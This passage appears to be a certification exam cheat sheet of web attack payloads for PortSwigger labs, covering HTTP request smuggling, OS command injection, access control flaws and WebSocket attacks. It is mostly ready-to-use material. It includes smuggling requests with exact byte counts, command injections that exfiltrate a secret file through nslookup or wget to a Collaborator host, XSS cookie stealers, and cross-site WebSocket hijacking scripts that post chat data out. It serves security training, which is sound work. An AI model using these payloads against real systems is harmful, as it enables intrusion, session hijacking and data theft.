TE obfuscation values to try: `Transfer-Encoding: xchunked`, `Transfer-Encoding : chunked`, `Transfer-Encoding:[tab]chunked`, empty `Transfer-Encoding:`, duplicate `Transfer-Encoding: chunked` + `Transfer-Encoding: foo=bar`.

### Identification (non-destructive)

**Smoke test:** a request with both headers hangs/timeout → front-end uses CL; returns `Invalid request` / 400 → front-end uses TE. Shortcut: **hangs = CL, Invalid = TE**.

**Scanner hint only:** right-click → Extensions → **HTTP Request Smuggler → Smuggle Probe** (once on `/`, once on the HTTP/2 request). Reports `CL.TE`, `TE.CL`, `TE.TE`, `H2.CL`, `H2.TE`, `multiCase`, `dualchunk`, `delayed response`. `multiCase` / `dualchunk` → obfuscation/duplicate TE needed (Lab 3). It misses the HTTP/2 family — always confirm by hand.

**Probe table** (all probes: `Content-Length: 6` + `Transfer-Encoding: chunked`, body shown):

| Probe | Body | Response | Verdict |
|---|---|---|---|
| A1 | `3\r\nabc\r\nX` | hangs / timeout | **CL.TE** |
| A2 | `1\r\nabc\r\nX` | instant `Invalid request` | front-end uses TE (TE.CL candidate) |
| A3 | `0\r\n\r\nX` | hangs → back-end CL (TE.CL); 200 → back-end TE (TE.TE candidate) | — |
| A4 | A3 body + 2nd obfuscated TE header | hangs → TE.TE | **TE.TE confirmed** |

**Confirm with a harmless cross-request differential:** smuggle a request to a non-existent path (`/404`) and send a normal request on the same connection — a 404 derived from your bytes proves the desync. **Never confirm with `/admin/delete...`.**

**HTTP/2 probes (the scanner never reports these)** — keep native HTTP/2, attack + normal request on one connection:

1. **H2.CL** — `POST / HTTP/2` with body `x=1` + embedded `GET /nope HTTP/1.1 ...` → 404 for your path on the follow-up.
2. **H2.TE via CRLF** — header `foo: bar\r\nTransfer-Encoding: chunked` + body `0\r\n\r\n` + smuggled request → 404 for your path.
3. **Request splitting** — header value `bar\r\n\r\nGET /nope HTTP/1.1\r\nHost: <TARGET>` → repeat until your connection receives someone else's 302.
4. **CL.0** — POST a static file with an inflated `Content-Length` → hang means the back-end never reads the body.
5. **Queue poisoning** — repeat a malformed prefix → your connection receives someone else's 302 + session.

**Recon hints for a desync:** `Server` / `Via` / `X-Cache` / `X-Served-By` headers; `/admin` answering 403 "blocked" before the app; browser speaking HTTP/2 (HTTP/1.1 downgrade behind it); a POST endpoint with a controllable body; a reflected input (search box, echoed `User-Agent`); a front-end that rewrites/ adds headers.

### Byte counting rules

- `\r` = 1 byte, `\n` = 1 byte → `\r\n` = 2 bytes. Chunk sizes are **hex**, `Content-Length` is **decimal**.
- Chunk terminator `0\r\n\r\n` = 5 bytes.
- **CL.TE +1 rule:** a prefix delivered after the 0-chunk needs `Content-Length` = prefix bytes + 1, so the back-end reads slightly past it.
- **TE.CL:** the outer `Content-Length` covers only the chunk-size line (`XX\r\n` → 4 bytes when the chunk size is two hex digits); the hex chunk size is the byte length of the smuggled request text **excluding** the final `0\r\n\r\n`. When the chunk is cut right before the inner request's blank line, the chunk terminator's `\r\n` **doubles as that blank line** — this is why the verified sizes `56`, `5c`, `70`, `81`, `87` work.
- Read the hex length by selecting the smuggled text in Inspector (92 = `5c`, 94 = `5e`, 112 = `70`, 129 = `81`, 135 = `87`).
- **Capture rule:** stored request without the full Cookie → grow the inner `Content-Length`; timeout → the claimed length is bigger than the victim's request, shrink it.
- Recompute outer CL, inner CL, and hex chunk size after **every** edit.

### Lab: HTTP request smuggling, basic CL.TE vulnerability

Attack request:

```http
POST / HTTP/1.1
Host: <TARGET>
Content-Type: application/x-www-form-urlencoded
Content-Length: 6
Transfer-Encoding: chunked

0

G
```

Normal request (same connection):

```http
POST / HTTP/1.1
Host: <TARGET>
Content-Type: application/x-www-form-urlencoded
Content-Length: 0

foo=bar
```

- Front-end (CL 6) forwards `0\r\n\r\nG`; back-end (TE) reads the 0-chunk as the terminator, so the leftover `G` prefixes the next request → `GPOST`:

```http
HTTP/1.1 403 Forbidden
Content-Type: application/json; charset=utf-8
X-Frame-Options: SAMEORIGIN
Connection: close
Content-Length: 27

"Unrecognized method GPOST"
```

### Lab: HTTP request smuggling, basic TE.CL vulnerability

Attack request:

```http
POST / HTTP/1.1
Host: <TARGET>
Content-Type: application/x-www-form-urlencoded
Content-Length: 4
Transfer-Encoding: chunked

56
GPOST / HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 6

0
```

Normal request:

```http
POST / HTTP/1.1
Host: <TARGET>
Content-Type: application/x-www-form-urlencoded
Content-Length: 3

foo=bar
```

- Chunk `56` = 86 bytes of smuggled request (excluding `0\r\n\r\n`). Front-end (TE) ends at the 0-chunk and forwards everything; back-end (CL 4) treats the rest of the socket as the next request → poisoned method.

### Lab: HTTP request smuggling, obfuscating the TE header

Detection: `0\r\n\r\nX` returns 200 (both sides read TE), so a second obfuscated TE header makes them disagree.

Attack request:

```http
POST / HTTP/1.1
Host: <TARGET>
Content-Type: application/x-www-form-urlencoded
Content-Length: 4
Transfer-Encoding: chunked
Transfer-Encoding: foo=bar

5c
GPOST / HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 11

x=1
0
```

Normal request: `POST /` with `Content-Length: 0` and body `foo=bar`.

- `x=1\r\n0\r\n\r\n` = 10 bytes → inner `Content-Length: 11` (+1 rule). Smuggled request = 92 bytes = `5c` (Inspector shows `05c`).

### Lab: confirming a CL.TE vulnerability via differential responses

Attack request:

```http
POST / HTTP/1.1
Host: <TARGET>
Content-Type: application/x-www-form-urlencoded
Content-Length: 35
Transfer-Encoding: chunked

0

GET /404 HTTP/1.1
X-Ignore: X
```

Normal request: `POST /` with `Content-Length: 0` and body `foo=bar` → returns the smuggled **404** (use this as the safe confirmation, not the delete).

### Lab: confirming a TE.CL vulnerability via differential responses

Attack request:

```http
POST / HTTP/1.1
Host: <TARGET>
Content-Type: application/x-www-form-urlencoded
Content-Length: 4
Transfer-Encoding: chunked

5e
POST /404 HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 11

x=1
0
```

Normal request: `POST /` with `Content-Length: 0` and body `foo=bar` → 404 confirms TE.CL.

### Lab: Exploiting CL.TE to bypass front-end security controls

Admin probe (read-only — do this first):

```http
POST / HTTP/1.1
Host: <TARGET>
Content-Type: application/x-www-form-urlencoded
Content-Length: 116
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
Host: localhost
Content-Type: application/x-www-form-urlencoded
Content-Length: 10

x=
```

Attack request (lab final step):

```http
POST / HTTP/1.1
Host: <TARGET>
Content-Type: application/x-www-form-urlencoded
Content-Length: 146
Transfer-Encoding: chunked

3
abc
0

GET /admin/delete?username=carlos HTTP/1.1
Host: localhost
Content-Type: application/x-www-form-urlencoded
Content-Length: 4

x=
```

Normal request: `POST /` with `Content-Length: 0` and body `foo=bar`.

- The admin panel only answers to `Host: localhost`. Front-end (CL) forwards the whole body, back-end (TE) ends at the 0-chunk and runs the smuggled request as the next one — bypassing the front-end path filter.

### Lab: Exploiting TE.CL to bypass front-end security controls

Admin probe (read-only — verified 112 bytes = `70`):

```http
POST / HTTP/1.1
Host: <TARGET>
Content-Type: application/x-www-form-urlencoded
Content-Length: 4
Transfer-Encoding: chunked

70
GET /admin HTTP/1.1
Host: localhost
Content-Type: application/x-www-form-urlencoded
Content-Length: 13

x=1
0
```

Attack request (blog form, chunk `81`):

```http
POST / HTTP/1.1
Host: <TARGET>
Content-Type: application/x-www-form-urlencoded
Content-Length: 4
Transfer-Encoding: chunked

81
GET /admin/delete?username=carlos HTTP/1.1
Host: localhost
Content-Type: application/x-www-form-urlencoded
Content-Length: 7

0
```

- Chunk `81` = 129 bytes; it stops right after `Content-Length: 7\r\n`, so the chunk terminator `\r\n` serves as the inner request's blank line, and inner `Content-Length: 7` = `0\r\n\r\n` (5 bytes) + 2 bytes of the next request.
- Verified live variant (mystery TE.CL lab, also solved with the blog method): keep `x=1` inside the chunk → chunk `87` = 135 bytes with inner `Content-Length: 13`, `Host: localhost`:

```http
POST / HTTP/1.1
Host: <TARGET>
Content-Type: application/x-www-form-urlencoded
Content-Length: 4
Transfer-Encoding: chunked

87
GET /admin/delete?username=carlos HTTP/1.1
Host: localhost
Content-Type: application/x-www-form-urlencoded
Content-Length: 13

x=1
```

### Lab: Exploiting CL.TE to reveal front-end request rewriting

Reflection probe (search box reflects the smuggled request, showing every header the front-end added):

```http
POST / HTTP/1.1
Host: <TARGET>
Content-Type: application/x-www-form-urlencoded
Content-Length: 124
Transfer-Encoding: chunked

0

POST / HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 200
Connection: close

search=test
```

- The reflected source shows the added header, e.g. `X-<random>-Ip: 120.88.35.142`. This part cost ~40 minutes in the real lab — **never guess the header name**.

Admin probe with the recovered header:

```http
POST / HTTP/1.1
Host: <TARGET>
Content-Type: application/x-www-form-urlencoded
Content-Length: 143
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
X-<random>-Ip: 127.0.0.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 10
Connection: close

x=1
```

Attack request: same shape as above but with `GET /admin/delete?username=carlos HTTP/1.1` and outer `Content-Length: 166`.

### Lab: Exploiting HTTP request smuggling to capture other users' requests

Attack request:

```http
POST / HTTP/1.1
Host: <TARGET>
Content-Type: application/x-www-form-urlencoded
Content-Length: 275
Transfer-Encoding: chunked

0

POST /post/comment HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 950
Cookie: session=<YOUR_SESSION>

csrf=<CSRF>&postId=5&name=Carlos+Montoya&email=carlos%40normal-user.net&website=&comment=test
```

- The oversized inner `Content-Length` makes the victim's next request become the stored comment body, cookies included. Refresh the post page, extract the victim's `session=` value, and visit `/my-account`.
- Stored but cookie incomplete → grow the inner `Content-Length` (the official 400 was too short); timeout → shrink it.

### Lab: Exploiting HTTP request smuggling to deliver reflected XSS

Confirm the reflection first (the scanner does **not** flag this):

```http
GET /post?postId=5 HTTP/2
Host: <TARGET>
User-Agent: a"/><script>alert(1)</script>
```

```html
<input required type="hidden" name="userAgent" value="a"/><script>alert(1)</script>
```

Attack request:

```http
POST / HTTP/1.1
Host: <TARGET>
Content-Type: application/x-www-form-urlencoded
Content-Length: 150
Transfer-Encoding: chunked

0

GET /post?postId=5 HTTP/1.1
User-Agent: a"/><script>alert(1)</script>
Content-Type: application/x-www-form-urlencoded
Content-Length: 5

x=1
```

### Lab: H2.CL request smuggling

Attack request (native HTTP/2 — do not downgrade):

```http
POST / HTTP/2
Host: <TARGET>
Content-Type: application/x-www-form-urlencoded
Content-Length: 5

x=1
GET /resources/js HTTP/1.1
Host: <EXPLOIT_HOST>
Content-Type: application/x-www-form-urlencoded
Content-Length: 3

x=
```

Normal request: `GET / HTTP/2` → repeat ~3-4× until you get `302` to `<EXPLOIT_HOST>/resources/js/`.

- Detection variant: smuggle `GET /asdfasdfasdf HTTP/1.1` + `X-Ignore: x` → 404 on the follow-up proves H2.CL (the pair sometimes returns 200 while the victim's request is interleaved — keep sending).
- Exploit server: Content-Type `text/javascript; charset=utf-8`, body `alert(document.cookie);`, file path `/resources/js`.

### Lab: HTTP/2 request smuggling via CRLF injection

Detection — Inspector → Request headers → add:

```text
Name : foo
Value : bar\r\nTransfer-Encoding: chunked
```

Attack request:

```http
POST / HTTP/2
Host: <TARGET>
Content-Type: application/x-www-form-urlencoded
Transfer-Encoding: chunked

0

POST / HTTP/1.1
Host: <TARGET>
Cookie: session=<YOUR_SESSION>
Content-Length: 1000
Content-Type: application/x-www-form-urlencoded

search=test
```

Normal request: `GET / HTTP/2` → 404 confirms the desync.

- "Recent searches" stores the victim's request tied to the session cookie. View the home page to read the captured request (includes `User-Agent (Victim)`), swap your `session=` cookie, and visit `/my-account`.
- `Content-Length: 1000` is sized to capture the full victim request; grow/shrink it as needed. The victim visits every ~15 s — automate with Intruder instead of manual re-sends.

### Lab: Response queue poisoning via H2.TE request smuggling

Attack request (native HTTP/2 — the scanner only reports anything here when you point it at the HTTP/2 request):

```http
POST /asdfafdasf HTTP/2
Host: <TARGET>
Content-Type: application/x-www-form-urlencoded
Transfer-Encoding: chunked

0

GET /asfasfasfasf HTTP/1.1
Host: <TARGET>
```

- Detection: `POST / HTTP/2` + `Transfer-Encoding: chunked` + body `0\r\n\r\nGET /asfasfasfasf HTTP/1.1\r\nX-Ignore: X`, follow-up `GET / HTTP/2` → 404.
- Automate in Intruder: Sniper, **Null payloads → continue indefinitely**, custom resource pool → **maximum concurrent 1, delay 800 ms**, Update Content-Length **unchecked**. First send a normal `GET /` and reuse its `session=...` cookie on the attack requests.
- A `302` with `Set-Cookie: session=...` is the admin login — reuse that cookie and go to `/my-account` (delete `carlos` only as the lab's final step).

### Lab: HTTP/2 request splitting via CRLF injection

Detection — Inspector → Request headers → add a header whose value splits the request (send the request to a non-existent path so your own response is a 404):

```text
Name : foo
Value : bar\r\n\r\nGET /asdfadf HTTP/1.1\r\nHost: <TARGET>
```

- The front-end downgrades the request and appends its own `\r\n\r\n`, which completes the smuggled request and poisons the response queue.
- Send repeatedly until your connection receives the admin login 302; copy the `Set-Cookie: session=...` value:

```http
HTTP/2 302 Found
Location: /my-account?id=administrator
Set-Cookie: session=<ADMIN_SESSION>; Secure; HttpOnly; SameSite=None
```

- If two sessions appear, test each with a request for an existing path to find the admin one. The admin logs in every ~10 s — use the Intruder null-payload loop.

### Lab: CL.0 request smuggling

Detection — POST a static endpoint with an inflated `Content-Length` and no body; a hang means the back-end ignores the body length:

```http
POST /resources/images/blog.svg HTTP/1.1
Host: <TARGET>
Content-Type: application/x-www-form-urlencoded
Content-Length: 20
```

Attack request (add `Connection: Keep-Alive`, enable HTTP/1 connection reuse, and use a **tab group → Send group in sequence (single connection)** with a normal `GET / HTTP/1.1`):

```http
POST /resources/images/blog.svg HTTP/1.1
Host: <TARGET>
Content-Type: application/x-www-form-urlencoded
Content-Length: 35
Connection: Keep-Alive

GET /admin HTTP/1.1
X-Ignore: X
```

- The normal request returns the smuggled response — start with `/admin` (read-only), then change the path to the lab's final step and recount the body length. Try other `/resources/*` static files if this endpoint is not vulnerable.

### Exam-ready variant payloads

**Foothold — steal a user/admin session (never destructive)**

```http
POST / HTTP/1.1
Host: <TARGET>
Content-Type: application/x-www-form-urlencoded
Content-Length: 35
Transfer-Encoding: chunked

0

GET /404 HTTP/1.1
X-Ignore: X
```

Send it, then a normal request on the same connection; a 404 proves the desync. Only after that swap your goal in: `Host: localhost` + `/admin` (read-only) for privilege escalation, or the comment/search capture payloads above for a victim session.

```http
POST /post/comment HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 950
Cookie: session=<YOUR_SESSION>

csrf=<CSRF>&postId=5&name=Carlos+Montoya&email=carlos%40normal-user.net&website=&comment=test
```

**Privilege escalation — read-only admin check before anything else**

```http
POST / HTTP/1.1
Host: <TARGET>
Content-Type: application/x-www-form-urlencoded
Content-Length: 4
Transfer-Encoding: chunked

70
GET /admin HTTP/1.1
Host: localhost
Content-Type: application/x-www-form-urlencoded
Content-Length: 13

x=1
0
```

CL.TE equivalent: the Lab 6 admin probe (`Content-Length: 116`, inner `GET /admin HTTP/1.1` + `Host: localhost`). When the front-end adds a header instead, recover it from the reflection probe first and smuggle `X-<random>-Ip: 127.0.0.1`.

**Data exfiltration — smuggled XSS with cookie exfiltration (Lab 10 variant)**

```http
POST / HTTP/1.1
Host: <TARGET>
Content-Type: application/x-www-form-urlencoded
Content-Length: 219
Transfer-Encoding: chunked

0

GET /post?postId=5 HTTP/1.1
User-Agent: a"/><script>document.location='https://YOUR-COLLABORATOR.oastify.com/?c='+document.cookie</script>
Content-Type: application/x-www-form-urlencoded
Content-Length: 5

x=1
```

- Changing the `User-Agent` value changes the outer `Content-Length` — this 219 was computed for the exfil payload above; recount after any edit.

**Data exfiltration — H2.CL exploit-server variant**

Exploit server body: `document.location='https://YOUR-COLLABORATOR.oastify.com/?c='+document.cookie;` with `Content-Type: text/javascript; charset=utf-8` and file path `/resources/js`, then use the Lab 11 attack request with `<EXPLOIT_HOST>`.

**Timed-victim automation (Intruder) — for labs where the victim/admin visits on a timer**

1. Send the attack request to Intruder, attack type **Sniper**.
2. Payload: **Null payloads** — generate 1000 or continue indefinitely.
3. Uncheck **Update Content-Length**.
4. Resource pool → new pool → **maximum concurrent requests 1** → delay **300–800 ms** (800 ms verified for response queue poisoning).
5. Start and watch for `302` + `Set-Cookie: session=...` (admin login) or the differential `404`.

**MCP solvers — protocol toggle note**

If driving Burp through MCP, check the response status line of `send_http1_request`, not the tool name: if the target answers `HTTP/2`, classic CL.TE/TE.CL can never land — set `project_options.http.http2.enable_http2 = false` first, and restore it to `true` after solving. Native HTTP/2 labs keep `enable_http2 = true`.

### Under pressure — the documented mistakes

- **Update Content-Length left ON** → every probe returns a clean 200. Untick it per tab.
- **Counting with non-printable characters hidden** → off-by-one `Content-Length`.
- **Sending attack + normal request on separate connections** → no cross-request effect ever appears; use a tab group / single connection / HTTP/1 connection reuse.
- **Concluding "no smuggling" after clean classic probes** on an HTTP/2 site → H2.CL, H2.TE, splitting and queue poisoning are invisible to them; switch to native HTTP/2.
- **Guessing the front-end's added header** → `/admin` stays 403; read the real `X-<random>-Ip` from the reflection first.
- **Manual re-sends against a timer-based victim** → use the Intruder null-payload loop.
- **Editing a smuggled request without recomputing** outer CL, inner CL, and hex chunk size.
- **Forgetting `/admin` may need `Host: localhost` or the reflected `X-<random>-Ip: 127.0.0.1`.**
- **Assuming a 400/200 proves the class** → require the cross-request differential effect (404 for your path, poisoned method, captured victim request, admin page).
- **Using the lab's `/admin/delete?username=carlos` as a confirmation step** → it is the lab objective only; in the exam confirm first with a read-only request.

## OS Command Injection {#os-command-injection}

Payloads from the verified write-up ([Command Injection](/posts/command_injection/)) plus the exam adaptations from the BSCP study repos. The injection point in the labs is the feedback form (usually the `email` field); the exam prize is `cat /home/carlos/secret` over an OOB channel. **DingyShark warning:** the `curl` backtick payload that works in the labs fails on the exam — standardize on the `nslookup -q=cname $(cat ...)` subdomain-exfil form, which works even with DNS-only callbacks.

### Lab: OS command injection, simple case

**Payloads**

```text
storeId=2; whoami
```

- Output is appended to the stock-check response. Separators to try: `;`, `|`, `||`, `&&`, `\n`, `$()`.

### Lab: Blind OS command injection with time delays

**Payloads**

```text
; sleep 10 #
||sleep+10||
```

URL-encode with Ctrl+U in Burp and try each input field. Repo variant:

```text
email=x||ping+-c+10+127.0.0.1||
```

### Lab: Blind OS command injection with output redirection

**Payloads**

```text
%0a whoami > /var/www/images/output.txt #
```

Then fetch `https://LAB-ID/image?filename=output.txt`. Repo variant:

```text
email=||whoami>/var/www/images/output.txt||
```

Common web roots: `/var/www/html/`, `/var/www/`, `/var/www/images/`, `/usr/local/apache2/htdocs/`.

### Lab: Blind OS command injection with out-of-band interaction

**Payloads**

```text
& nslookup YOUR-COLLABORATOR.oastify.com #
```

Repo variant:

```text
email=x||nslookup+x.YOUR-COLLABORATOR.oastify.com||
```

- Poll Collaborator to identify the vulnerable field. `nslookup`, `dig`, `curl`, `wget` all work.

### Lab: Blind OS command injection with out-of-band data exfiltration

**Payloads**

```text
+%26+nslookup+$(whoami).YOUR-COLLABORATOR.oastify.com+%23
```

(already URL-encoded; decoded: `& nslookup $(whoami).YOUR-COLLABORATOR.oastify.com #`)

- The command output arrives as a subdomain label in the DNS query. Repo variant: ``email=||nslookup+`whoami`.YOUR-COLLABORATOR.oastify.com||``.

**Exam payload (DingyShark/py-us3r — read the secret, not just whoami):**

```text
nslookup -q=cname $(cat /home/carlos/secret).YOUR-COLLABORATOR.oastify.com
```

### Bypass tips (from the write-up)

```text
%0a       newline — try when other characters are filtered
${IFS}    space bypass
%09       tab (URL-encoded)
```

### Exam variant: admin panel ImgSize command injection (DingyShark)

```text
/admin-panel/admin_image?image=/blog/posts/50.jpg&ImageSize="200||nslookup+$(cat+/home/carlos/secret).YOUR-COLLABORATOR.oastify.com%26"
```

or:

```text
ImgSize="`/usr/bin/wget%20--post-file%20/home/carlos/secret%20https://YOUR-COLLABORATOR.oastify.com/`"
```

### Exam variant: OS command injection inside XML admin user import

```xml
<?xml version="1.0" encoding="UTF-8"?>
<users>
    <user>
        <username>Example1</username>
        <email>example1@domain.com&`nslookup -q=cname $(cat /home/carlos/secret).YOUR-COLLABORATOR.oastify.com`</email>
    </user>
</users>
```

## Path Traversal {#path-traversal}

> **TODO** - add Path Traversal payloads.

## Access Control Vulnerabilities {#access-control-vulnerabilities}

Techniques from the verified write-up ([Broken Access Control](/posts/access_control/)) plus the exam adaptations from the BSCP study repos. These labs are mostly parameter tampering — the payloads are the values you inject into cookies, JSON bodies, headers, URLs and methods. Stage-2 exam pattern: find `roleid`/`Admin` in a response or cookie and flip it.

### Lab: Unprotected admin functionality

**Payloads**

```text
GET /administrator-panel HTTP/1.1
```

- Found via `robots.txt` (`Disallow: /administrator-panel`) or gobuster with SecLists: `gobuster dir -u http://LAB_URL -w /usr/share/wordlists/seclists/Discovery/Web-Content/common.txt`.

### Lab: Unprotected admin functionality with unpredictable URL

**Payloads**

```text
(view-page-source → JS reveals the admin path)
```

- Search every loaded script (`Ctrl+U`, DevTools `Ctrl+Shift+F`) for `admin`, `panel`, `dashboard`.

### Lab: User role controlled by request parameter

**Payloads**

```text
Cookie: session=...; Admin=true
```

- The login response sets a forgeable `Admin=false` cookie/value — flip it to `true` and `/admin` opens.

### Lab: User role can be modified in user profile

**Payloads**

```json
{"email": "you@example.com", "roleid": 2}
```

- The email-change response leaks `roleid` in JSON. Add/modify it to `2` (admin). **DingyShark exam tip:** if `0-10` don't work, Intruder-brute `roleid` from 0 to 100.

**Exam variant (py-us3r stage 2 — roleid smuggled into the update-email request):**

```http
POST /update-email HTTP/1.1
...

{
	"email":"test@test.com",
	"roleid":$0$
}
```

(`$0$` = Intruder numeric payload 0-100.)

### Lab: User ID controlled by request parameter

**Payloads**

```text
GET /my-account?id=carlos HTTP/1.1
```

- Classic IDOR: change `?id=wiener` to `?id=carlos` and read the API key.

### Lab: User ID controlled by request parameter with unpredictable user IDs

**Payloads**

```text
GET /blogs?userId=<CARLOS-GUID> HTTP/1.1
GET /my-account?id=<CARLOS-GUID> HTTP/1.1
```

- GUIDs leak from post author links (`/blogs?userId=8a202b10-...`). Grab carlos's GUID from his posts, then swap it into the account page.

### Lab: User ID controlled by request parameter with data leakage in redirect

**Payloads**

```text
Intercept GET /my-account?id=wiener → change to ?id=carlos → Forward (do not follow the redirect in the browser)
```

- carlos's API key leaks in the response **body** before the 302 to login. Browser follow hides it; Burp Forward shows it.

### Lab: URL-based access control can be circumvented

**Payloads**

```http
GET /?username=carlos HTTP/1.1
X-Original-URL: /admin/delete
```

- The front-end bans `/admin/*`; the back-end framework honors `X-Original-URL`. Repo short form: `X-Original-Url: /admin`. Try also `X-Rewrite-URL`.

### Lab: User ID controlled by request parameter with password disclosure

**Payloads**

```text
GET /my-account?id=administrator HTTP/1.1
```

- The account page renders the real password in the masked input's `value` attribute: `<input type="password" name="password" value="[actual]">`. Log in with it, delete carlos.

### Lab: Insecure direct object references

**Payloads**

```text
GET /download-transcript/1.txt HTTP/1.1
```

- Chat transcripts are sequential static files. Your download is `2.txt`; `1.txt` belongs to carlos and contains his plaintext password.

### Lab: Method-based access control can be circumvented

**Payloads**

```http
GET /admin-roles?username=wiener&action=upgrade HTTP/1.1
Cookie: session=<WIENER-SESSION>
```

- Access control is enforced on POST only — resend the same action as GET with your own (low-privileged) session cookie.

### Lab: Multi-step process with no access control on one step

**Payloads**

```http
POST /admin-roles HTTP/1.1
Cookie: session=<WIENER-SESSION>

username=wiener&action=upgrade
```

- Replay only the **final confirmation** request with wiener's cookie — the step never visited has no check.

### Lab: Referer-based access control

**Payloads**

```http
GET /admin-roles?username=wiener&action=upgrade HTTP/1.1
Referer: https://LAB-ID.web-security-academy.net/admin
Cookie: session=<WIENER-SESSION>
```

- The server authorizes on the `Referer` header alone — keep the admin Referer, swap in wiener's cookie.

## Authentication {#authentication}

> **TODO** - add Authentication payloads.

## WebSockets {#websockets}

Exam-ready WebSocket payloads and bypass techniques from the verified write-up ([WebSockets](/posts/websockets/)), PortSwigger Academy, and the BSCP study repos. Only three PortSwigger WebSocket labs exist; they are covered first, followed by the extra exam-ready payloads, bypass cheat sheet, Burp workflow, and checklist.

### Lab: Manipulating WebSocket messages to exploit vulnerabilities

**Payloads**

```text
{"user":"You","content":"<img src=1 onerror='alert(window.origin)'>"}
```

**Exam payload:**

```text
{"user":"You","content":"<img src=1 oNeRrOr=fetch(`https://YOUR-COLLABORATOR.oastify.com/?c=`+encodeURIComponent(document.cookie))>"}
```

**Exam-ready alert proof (same message context):**

```text
{"user":"You","content":"<img src=1 oNeRrOr=alert`1`>"}
```

- Write something in Live Chat, capture the WebSocket message in Burp Proxy → WebSocket history → Send to Repeater, change the message payload to inject XSS. The server HTML-encodes `<` and `>` but the event-handler check is case-sensitive, so `oNeRrOr` bypasses it. Backtick-delimited `fetch` avoids quote escaping. Swap `alert` for the cookie stealer whenever you want the support agent's session.

---

### Lab: Manipulating the WebSocket handshake to exploit vulnerabilities

**Payloads**

```
X-Forwarded-For: 1.1.1.1
```

```text
{"message":"<img src=1 oNeRrOr=alert`1`>"}
```

**Exam payload:**

```
X-Forwarded-For: 1.1.1.1
```

```text
{"message":"<img src=1 oNeRrOr=document.location=`https://YOUR-COLLABORATOR.oastify.com/?c=`+document.cookie>"}
```

- The lab IP-blacklists your connection after suspicious payloads. Add `X-Forwarded-For: 1.1.1.1` to the WebSocket handshake in Burp Repeater (WebSocket history → Send to Repeater → add header → Connect/Reconnect), then send the message with mixed-case `oNeRrOr` event handler to bypass `htmlEncode()`. The cookie stealer exfiltrates the support agent's session to your Collaborator.

---

### Lab: Cross-site WebSocket hijacking

**Payloads**

```javascript
<script>
var ws = new WebSocket('wss://YOUR-LAB-ID.web-security-academy.net/chat');
ws.onopen = function() { ws.send('READY'); };
ws.onmessage = function(event) {
    fetch('https://YOUR-COLLABORATOR.oastify.com/log?c=' + encodeURIComponent(event.data), {method: 'POST', mode: 'no-cors'});
};
</script>
```

**Exam payload (standalone — host on the exploit server):**

```javascript
<script>
var ws = new WebSocket('wss://YOUR-LAB-ID.web-security-academy.net/chat');
ws.onopen = function() { ws.send('READY'); };
ws.onmessage = function(event) {
    fetch('https://YOUR-COLLABORATOR.oastify.com/log?c=' + encodeURIComponent(event.data), {method: 'POST', mode: 'no-cors'});
};
</script>
```

**Exam variant — POST-body exfiltration (DingyShark style):**

```javascript
<script>
var ws = new WebSocket('wss://YOUR-LAB-ID.web-security-academy.net/chat');
ws.onopen = function() { ws.send('READY'); };
ws.onmessage = function(event) {
    fetch('https://YOUR-COLLABORATOR.oastify.com', {
        method: 'POST',
        mode: 'no-cors',
        body: event.data
    });
};
</script>
```

- The session cookie is `SameSite=None` with no CSRF token in the WebSocket handshake. A malicious page on a different origin can open a WebSocket to the target, the browser attaches the session cookie automatically, and the server sends the full chat history on connection. Store the script on the exploit server → DELIVER TO VICTIM → check the Collaborator access log for chat messages containing the password reset secret, then log in as `carlos` with that secret.

---

### Exam-Ready WebSocket Payload Bank

Extra payloads and variants from the write-up that apply across the three lab classes — use these when the lab's stock payload is filtered or when the exam target uses a different message shape.

#### Basic XSS via WebSocket message

```json
{"message":"<img src=1 onerror='alert(1)'>"}
```

#### Case-bypass XSS / htmlEncode() bypass

```json
{"message":"<img src=1 oNeRrOr=alert`1`>"}
```

- The event-handler blocklist checks lowercase names only; mixed-case `oNeRrOr` still executes in the browser.

#### Support-agent cookie stealer (message context)

```text
{"user":"You","content":"<img src=1 oNeRrOr=fetch(`https://YOUR-COLLABORATOR.oastify.com/?c=`+encodeURIComponent(document.cookie))>"}
```

#### Support-agent redirect stealer (handshake lab message context)

```text
{"message":"<img src=1 oNeRrOr=document.location=`https://YOUR-COLLABORATOR.oastify.com/?c=`+document.cookie>"}
```

#### Full WebSocket handshake with IP-spoofing header

```http
GET /chat HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Upgrade: websocket
Connection: Upgrade
Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==
Sec-WebSocket-Version: 13
Origin: https://YOUR-LAB-ID.web-security-academy.net
X-Forwarded-For: 1.1.1.1
Cookie: session=YOUR-SESSION-COOKIE
```

- In Burp Repeater the handshake request and WebSocket frames are separate: add/modify the header, click **Connect**/**Reconnect**, then send the message frame.

#### Blind WebSocket data exfiltration (base64)

```javascript
<script>
var ws = new WebSocket('wss://YOUR-LAB-ID.web-security-academy.net/chat');
ws.onopen = function() { ws.send('READY'); };
ws.onmessage = function(event) {
    fetch('https://YOUR-COLLABORATOR.oastify.com/?data=' + btoa(event.data), {mode: 'no-cors'});
};
</script>
```

#### Alternate JSON XSS event payloads

```json
{"message":"<svg><animatetransform onbegin=alert(1)>"}
```

```json
{"content":"<img src=1 onerror=alert`document.domain`>"}
```

#### WebSocket DOM XSS source note

`WebSocket()` is listed in botesjuan's DOM XSS source/sink list alongside `postMessage()`, `eval()`, `document.write()`, `innerHTML`, and `JSON.parse()`. Any attacker-controlled value reaching `new WebSocket(...)` or handled in `onmessage` is a potential DOM XSS source/sink.

### Bypass Techniques Cheat Sheet

| Technique | Payload / Action | When to use |
| :-- | :-- | :-- |
| IP blacklist bypass | `X-Forwarded-For: 1.1.1.1` in the handshake, then Connect/Reconnect | Lab 2; repeated event-handler payloads got your IP blocked |
| Case-sensitive event-handler filter bypass | `oNeRrOr` instead of `onerror` (also try `OnError`, `ONERROR`) | `htmlEncode()` escapes `<`/`>` and lowercase `onerror` is blocked |
